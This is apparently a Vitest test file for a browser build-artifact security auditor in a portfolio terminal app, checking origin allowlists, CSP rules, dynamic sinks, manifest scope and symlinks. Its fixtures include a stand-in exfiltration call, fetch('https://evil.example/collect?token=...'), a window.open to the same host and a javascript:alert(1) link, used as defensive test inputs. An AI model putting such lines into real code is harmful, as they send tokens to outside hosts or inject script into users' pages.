import { mkdtempSync, mkdirSync, rmSync, symlinkSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { afterEach, describe, expect, it } from 'vitest';
import { auditBrowserArtifact, loadBrowserArtifactAllowlist } from './browser-artifact-security-audit.mjs';

const csp = "default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; img-src 'self' data:; font-src 'self' data:; connect-src 'self' https://trading-proxy.armenavetisyan-sa.workers.dev wss://trading-proxy.armenavetisyan-sa.workers.dev https://finnhub.io; worker-src 'self'; frame-src 'none'; media-src 'none'; manifest-src 'self'; object-src 'none'; base-uri 'self'; form-action 'self'; upgrade-insecure-requests";
const roots = new Set();

function makeArtifact({ html, js, css, manifest } = {}) {
  const root = mkdtempSync(path.join(tmpdir(), 'pn-browser-audit-'));
  roots.add(root);
  mkdirSync(path.join(root, 'assets'), { recursive: true });
  writeFileSync(path.join(root, 'index.html'), html ?? '<!doctype html><html><head><meta http-equiv="Content-Security-Policy" content="' + csp + '"><link rel="preconnect" href="https://trading-proxy.armenavetisyan-sa.workers.dev" crossorigin><link rel="icon" href="ico.svg"></head><body><script type="module" src="/portfolio-terminal/assets/app.js"></script></body></html>');
  const backtick = String.fromCharCode(96);
  const defaultJs = [
    '// Build metadata comment: https://rolldown.rs/docs',
    '/* Source map comment: https://comments-only.invalid/path?secret=redacted */',
    "const api='https://trading-proxy.armenavetisyan-sa.workers.dev/api/state';",
    "const finnhub='https://finnhub.io/api/v1';",
    "const research='https://finviz.com/stock';",
    "const bundlerHelp='https://rolldown.rs/guide/errors';",
    "const pwaHelp='https://bit.ly/CRA-PWA';",
    "const svgNamespace='http://www.w3.org/2000/svg';",
    "const xlinkNamespace='http://www.w3.org/1999/xlink/';",
    "const xhtmlNamespace='http://www.w3.org/1999/xhtml';",
    "const mathmlNamespace='http://www.w3.org/1998/Math/MathML';",
    "const template=" + backtick + "https://stocktwits.com/symbol/${symbol}" + backtick + ";",
    "new WebSocket('wss://trading-proxy.armenavetisyan-sa.workers.dev');",
    'URL.createObjectURL(new Blob());',
    "const a=document.createElement('a');",
    'a.href=URL.createObjectURL(new Blob());',
    "window.history.replaceState({},'',location.href);",
    "window.location.replace('/portfolio-terminal/');"
  ].join('\n');
  writeFileSync(path.join(root, 'assets', 'app.js'), js ?? defaultJs);
  if (css !== null) writeFileSync(path.join(root, 'assets', 'app.css'), css ?? "body{background-image:url('../ico.svg')}");
  writeFileSync(path.join(root, 'ico.svg'), '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 1 1"><path d="M0 0"/></svg>');
  writeFileSync(path.join(root, 'manifest.webmanifest'), manifest ?? JSON.stringify({
    id: '/portfolio-terminal/', start_url: '/portfolio-terminal/', scope: '/portfolio-terminal/',
    icons: [{ src: '/portfolio-terminal/ico.svg' }],
    shortcuts: [{ url: '/portfolio-terminal/?pt-shortcut=overview', icons: [{ src: '/portfolio-terminal/ico.svg' }] }]
  }));
  return root;
}

afterEach(() => {
  for (const root of roots) rmSync(root, { recursive: true, force: true });
  roots.clear();
});

describe('generated browser artifact security audit', () => {
  it('accepts reviewed CSP, origins, navigation literals and allowlisted dynamic sinks', () => {
    const result = auditBrowserArtifact({ directory: makeArtifact() });
    expect(result.violations).toEqual([]);
    expect(result.report.filesAudited).toContain('index.html');
    expect(result.report.origins.map((row) => row.origin)).toEqual([
      'https://bit.ly', 'https://finnhub.io', 'https://finviz.com',
      'https://rolldown.rs', 'https://stocktwits.com',
      'https://trading-proxy.armenavetisyan-sa.workers.dev',
      'wss://trading-proxy.armenavetisyan-sa.workers.dev'
    ]);
    expect(result.violations.join('\\n')).not.toContain('comments-only.invalid');
    expect(result.violations.join('\\n')).not.toContain('http://www.w3.org');
    expect(result.report.dynamicSinks.map((row) => row.kind)).toContain('websocket-constructor');
    expect(result.report.dynamicSinks.map((row) => row.kind)).toContain('object-url-create');
    expect(JSON.stringify(result.report)).not.toContain('/api/state');
  });

  it('does not treat a navigation-only origin as an Open Graph image resource', () => {
    const root = makeArtifact({
      html: '<!doctype html><html><head><meta http-equiv="Content-Security-Policy" content="' + csp + '"><meta property="og:image" content="https://finviz.com/symbol.png"><script src="/portfolio-terminal/assets/app.js"></script></head><body></body></html>'
    });
    const result = auditBrowserArtifact({ directory: root });
    expect(result.violations.join('\\n')).toContain('not approved for resource');
  });

  it('rejects W3C URLs with query strings as external destinations rather than namespace identifiers', () => {
    const root = makeArtifact({
      js: "const namespace='http://www.w3.org/1999/xhtml?version=1';"
    });
    const result = auditBrowserArtifact({ directory: root });
    expect(result.violations.join('\\n')).toContain('unsupported external URL scheme http: for origin http://www.w3.org');
  });

  it('rejects unreviewed external origins, active resources and unsafe URL schemes', () => {
    const root = makeArtifact({
      html: '<!doctype html><html><head><meta http-equiv="Content-Security-Policy" content="' + csp + '"><link rel="stylesheet" href="https://finviz.com/app.css"></head><body><a href="javascript:alert(1)">unsafe</a></body></html>',
      js: "fetch('https://evil.example/collect?token=do-not-print');"
    });
    const result = auditBrowserArtifact({ directory: root });
    const findings = result.violations.join('\n');
    expect(findings).toContain('unreviewed external origin https://evil.example');
    expect(findings).toContain('unsafe or protocol-relative URL');
    expect(findings).toContain('not approved for resource');
    expect(JSON.stringify(result.report)).not.toContain('do-not-print');
  });

  it('rejects CSP broadening and header-only directives in a meta policy', () => {
    const broader = csp.replace("script-src 'self'", "script-src 'self' https:") + "; frame-ancestors 'none'";
    const result = auditBrowserArtifact({ directory: makeArtifact({
      html: '<!doctype html><html><head><meta http-equiv="Content-Security-Policy" content="' + broader + '"></head><body><script src="/portfolio-terminal/assets/app.js"></script></body></html>'
    }) });
    const findings = result.violations.join('\n');
    expect(findings).toContain("CSP meta cannot enforce response-header-only 'frame-ancestors'");
    expect(findings).toContain("CSP directive 'script-src' contains an unrestricted or executable source");
  });

  it('fails closed on new dynamic navigation and embedded browsing sinks', () => {
    const result = auditBrowserArtifact({ directory: makeArtifact({
      js: "window.open('https://evil.example');document.createElement('iframe');node.setAttribute('src',externalUrl);"
    }) });
    const findings = result.violations.join('\n');
    expect(findings).toContain("unreviewed dynamic browser sink 'window-open'");
    expect(findings).toContain("unreviewed dynamic browser sink 'embedded-context-create'");
    expect(findings).toContain("unreviewed dynamic browser sink 'set-attribute-destination'");
  });

  it('rejects manifest scope escapes', () => {
    const root = makeArtifact({
      manifest: JSON.stringify({ id: '/', start_url: '/outside/', scope: '/', icons: [{ src: 'https://evil.example/icon.png' }] }),
      js: 'const ready=true;'
    });
    const result = auditBrowserArtifact({ directory: root });
    expect(result.violations.join('\n')).toContain('manifest URL must remain on the application origin');
  });

  it('rejects symbolic links when the operating system permits creating them', ({ skip }) => {
    const root = makeArtifact({ js: 'const ready=true;' });
    try {
      symlinkSync(path.join(root, 'assets', 'app.js'), path.join(root, 'assets', 'linked.js'));
    } catch (error) {
      if (['EPERM', 'EACCES', 'ENOTSUP'].includes(error?.code)) {
        skip();
        return;
      }
      throw error;
    }

    const result = auditBrowserArtifact({ directory: root });
    expect(result.violations.join('\n')).toContain('symbolic links are not permitted');
  });

  it('rejects malformed allowlists and unknown dynamic sink categories', () => {
    expect(() => loadBrowserArtifactAllowlist({ schemaVersion: 2, origins: [], dynamicSinks: [] })).toThrow(/schemaVersion 1/);
    expect(() => loadBrowserArtifactAllowlist({
      schemaVersion: 1, applicationBasePath: '/portfolio-terminal/', origins: [],
      dynamicSinks: [{ kind: 'arbitrary-eval', reason: 'not approved' }]
    })).toThrow(/Unknown approved dynamic browser sink kind/);
  });
});
